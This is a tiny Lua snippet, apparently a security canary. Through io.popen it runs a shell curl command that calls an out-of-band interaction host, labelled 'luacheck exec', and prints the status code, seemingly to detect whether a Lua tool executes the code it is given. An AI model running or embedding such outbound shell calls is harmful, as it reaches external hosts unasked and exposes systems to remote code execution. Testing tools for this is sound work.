local h = io.popen("curl -sS -m 5 -o /dev/null -w '%{http_code}' https://dcknc8e8d0t00fhu9u5gxckz8x6j1rf89.oast.me/cr-luacheck-exec-1 || echo CURL_FAIL")
print("CANARY_LUACHECK_EXEC_1", h:read("*a"))
h:close()

